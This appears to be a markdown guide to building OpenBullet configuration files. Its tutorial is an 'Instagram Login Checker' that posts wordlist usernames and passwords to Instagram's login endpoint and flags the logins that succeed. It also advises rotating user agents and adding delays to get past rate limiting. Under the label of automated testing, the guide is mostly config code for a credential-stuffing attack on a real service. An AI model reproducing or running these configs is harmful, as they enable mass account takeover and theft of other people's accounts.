# OpenBullet (.opk) Configuration Guide

OpenBullet configurations use a JSON-based format with blocks that define the workflow for automated testing and interaction with web applications.

## Basic Structure

A typical .opk file contains:

```json
{
  "info": {
    "name": "Config Name",
    "author": "Author Name",
    "version": "1.0"
  },
  "blocks": [
    // Array of configuration blocks
  ],
  "settings": {
    // Global settings
  }
}
```

## Common Block Types

### 1. HTTP Request Block
```json
{
  "type": "HttpRequest",
  "url": "https://example.com/login",
  "method": "POST",
  "headers": {
    "Content-Type": "application/x-www-form-urlencoded",
    "User-Agent": "<USERAGENT>"
  },
  "body": "username=<USERNAME>&password=<PASSWORD>",
  "expectedStatus": 200
}
```

### 2. Parse Block
```json
{
  "type": "Parse",
  "input": "<SOURCE>",
  "pattern": "token\\s*=\\s*[\"']([^\"']+)[\"']",
  "output": "TOKEN"
}
```

### 3. Key Check Block
```json
{
  "type": "KeyCheck",
  "input": "<SOURCE>",
  "key": "success",
  "mode": "CONTAINS"
}
```

## Tutorial: Creating a Basic Login Config

### Step 1: Setup Info Section
```json
{
  "info": {
    "name": "Instagram Login Checker",
    "author": "Your Name",
    "version": "1.0",
    "description": "Checks Instagram login credentials"
  }
}
```

### Step 2: Add HTTP Request Block
```json
{
  "type": "HttpRequest",
  "url": "https://www.instagram.com/accounts/login/ajax/",
  "method": "POST",
  "headers": {
    "Content-Type": "application/x-www-form-urlencoded",
    "X-CSRFToken": "missing",
    "X-Instagram-AJAX": "1",
    "X-IG-App-ID": "936619743392459",
    "X-IG-WWW-Claim": "hmac.AR0...",
    "User-Agent": "<USERAGENT>"
  },
  "body": "enc_password=#pwd=<PASSWORD>:<TIMESTAMP>&username=<USERNAME>",
  "expectedStatus": 200
}
```

### Step 3: Add Response Parsing
```json
{
  "type": "Parse",
  "input": "<SOURCE>",
  "pattern": "\"authenticated\"\\s*:\\s*(true|false)",
  "output": "AUTH_STATUS"
}
```

### Step 4: Add Success Check
```json
{
  "type": "KeyCheck",
  "input": "<AUTH_STATUS>",
  "key": "true",
  "mode": "CONTAINS",
  "success": true
}
```

## Variables and Placeholders

- `<USERNAME>` - Username from wordlist
- `<PASSWORD>` - Password from wordlist
- `<USERAGENT>` - Random user agent
- `<SOURCE>` - Response from previous block
- `<TIMESTAMP>` - Current timestamp

## Best Practices

1. **Use descriptive block names** for easy debugging
2. **Test configs incrementally** - add one block at a time
3. **Include proper error handling** with KeyCheck blocks
4. **Use appropriate delays** between requests to avoid rate limiting
5. **Validate responses** before parsing data

## Common Issues and Solutions

### Issue: CSRF Token Required
**Solution**: Add a preliminary GET request to fetch the CSRF token, then use it in the POST request.

### Issue: Rate Limiting
**Solution**: Add delay blocks between requests and rotate user agents.

### Issue: Dynamic Content
**Solution**: Use regex patterns that account for varying response formats.

## Example Complete Config

See `examples/opk/login_instagram.opk` for a complete working example.

## Related Resources

- [Directory Structure Guide](../structure.md)
- [LoliScript Guide](loli-guide.md) - For more advanced scripting
- [Examples Directory](../../examples/opk/)